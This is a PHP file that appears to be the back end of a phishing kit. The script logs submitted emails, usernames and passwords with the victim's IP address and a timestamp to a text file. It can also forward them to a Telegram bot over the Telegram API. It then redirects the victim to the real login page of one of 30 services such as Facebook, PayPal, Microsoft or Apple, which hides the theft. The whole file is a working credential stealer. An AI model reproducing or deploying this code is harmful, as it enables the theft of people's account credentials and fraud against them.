<?php
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $email = $_POST['email'] ?? $_POST['username'] ?? 'Unknown';
    $pass = $_POST['pass'] ?? $_POST['password'] ?? 'Unknown';
    $ip = $_SERVER['REMOTE_ADDR'];
    $time = date('Y-m-d H:i:s');
    
    $file = fopen("usernames.txt", "a");
    fwrite($file, "[$time] Email: $email | Pass: $pass | IP: $ip\n");
    fclose($file);
    
    $tg_token = "";
    $tg_chat = "";
    if (!empty($tg_token) && !empty($tg_chat)) {
        $msg = "🔴 New Credentials!\n\n📧 Email: $email\n🔑 Pass: $pass\n🌐 IP: $ip\n🕒 Time: $time";
        $url = "https://api.telegram.org/bot$tg_token/sendMessage?chat_id=$tg_chat&text=" . urlencode($msg);
        @file_get_contents($url);
    }
    
    $redirect = "https://www.google.com"; 
    if (file_exists("template_name.txt")) {
        $t = trim(file_get_contents("template_name.txt"));
        $urls = [
            "1" => "https://www.facebook.com", "2" => "https://www.instagram.com",
            "3" => "https://accounts.google.com", "4" => "https://www.netflix.com/login",
            "5" => "https://accounts.spotify.com", "6" => "https://login.microsoftonline.com",
            "7" => "https://twitter.com/login", "8" => "https://accounts.snapchat.com",
            "9" => "https://www.tiktok.com/login", "10" => "https://github.com/login",
            "11" => "https://www.dropbox.com/login", "12" => "https://www.linkedin.com/login",
            "13" => "https://www.pinterest.com/login", "14" => "https://www.reddit.com/login",
            "15" => "https://www.twitch.tv/login", "16" => "https://vk.com/login",
            "17" => "https://web.telegram.org", "18" => "https://discord.com/login",
            "19" => "https://www.paypal.com/signin", "20" => "https://store.steampowered.com/login",
            "21" => "https://www.adobe.com", "22" => "https://signin.ebay.com",
            "23" => "https://appleid.apple.com", "24" => "https://www.amazon.com",
            "25" => "https://login.yahoo.com", "26" => "https://account.proton.me",
            "27" => "https://www.quora.com", "28" => "https://www.roblox.com/login",
            "29" => "https://www.epicgames.com", "30" => "https://wordpress.com/wp-login.php"
        ];
        if (isset($urls[$t])) $redirect = $urls[$t];
    }
    header("Location: " . $redirect);
    exit();
}
?>
